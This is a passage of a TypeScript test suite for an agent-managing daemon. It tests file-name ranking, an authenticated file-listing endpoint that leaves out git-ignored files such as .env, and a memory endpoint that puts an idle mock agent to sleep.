    const files = ["packages/daemon/src/app.ts", "src/app.tsx", "README.md", ...Array.from({ length: 100 }, (_, i) => `gen/file-${i}.ts`)]
    const r = rankFiles(files, "src/ap")
    expect(r[0]?.path).toBe("src/app.tsx")
    expect(r[0]?.hits).toEqual([0, 1, 2, 3, 4, 5])
    expect(rankFiles(files, "zzz")).toEqual([])
    expect(rankFiles(files, "").length).toBe(FILES_LIMIT)
    expect(rankFiles(files, "@READ")[0]?.path).toBe("README.md")
  })

  test("GET /api/files lists git ls-files matches, never ignored files, and needs the key", async () => {
    const root = d.runtime.projectRoot
    Bun.spawnSync(["git", "init", "-q"], { cwd: root })
    mkdirSync(join(root, "src"), { recursive: true })
    writeFileSync(join(root, "src", "app.ts"), "export {}\n")
    writeFileSync(join(root, "notes.md"), "hi\n")
    writeFileSync(join(root, ".env"), "TOKEN=secret\n")
    writeFileSync(join(root, ".gitignore"), ".env\n*.sock\n.baton/\n")
    expect((await api("/api/files?q=app", undefined, false)).status).toBe(401)
    expect((await api("/api/files?q=app", undefined, "wrong")).status).toBe(401)
    const r = await api("/api/files?q=app")
    expect(r.status).toBe(200)
    const j = (await r.json()) as { files: { path: string; hits: number[] }[] }
    expect(j.files[0]?.path).toBe("src/app.ts")
    const all = (await (await api("/api/files?q=")).json()) as { files: { path: string }[] }
    const paths = all.files.map((f) => f.path)
    expect(paths).toContain("notes.md")
    expect(paths).not.toContain(".env")
    expect(paths.every((p) => !p.startsWith("/") && !p.includes(".."))).toBe(true)
    // read-only: no other method
    expect((await api("/api/files", { q: "x" })).status).toBe(404)
  })
})

describe("memory panel", () => {
  test("GET /api/memory: machine numbers and agents; POST /api/sleep puts an idle worker to sleep", async () => {
    expect((await api("/api/memory", undefined, false)).status).toBe(401)
    const w = await d.runtime.spawn({ adapter: "mock", name: "memw", approval: "yolo", options: { speed: 0 } })
    const end = Date.now() + 5000
    while (d.runtime.state.agents.get(w.agentId)?.status !== "ready" && Date.now() < end) await Bun.sleep(10)
    const m = (await (await api("/api/memory")).json()) as { total: number; pressure: string; agents: { id: string; name: string; sleepable: boolean }[] }
    expect(m.total).toBeGreaterThan(0)
    expect(["ok", "low", "critical"]).toContain(m.pressure)
    expect(m.agents.some((a) => a.id === w.agentId)).toBe(true)
    const r = (await (await api("/api/sleep", { agentId: w.agentId })).json()) as { ok: boolean }
    expect(r.ok).toBe(true)
    expect(d.runtime.state.agents.get(w.agentId)?.status).toBe("sleeping")
    await d.runtime.kill(w.agentId)
  }, 60_000)
})
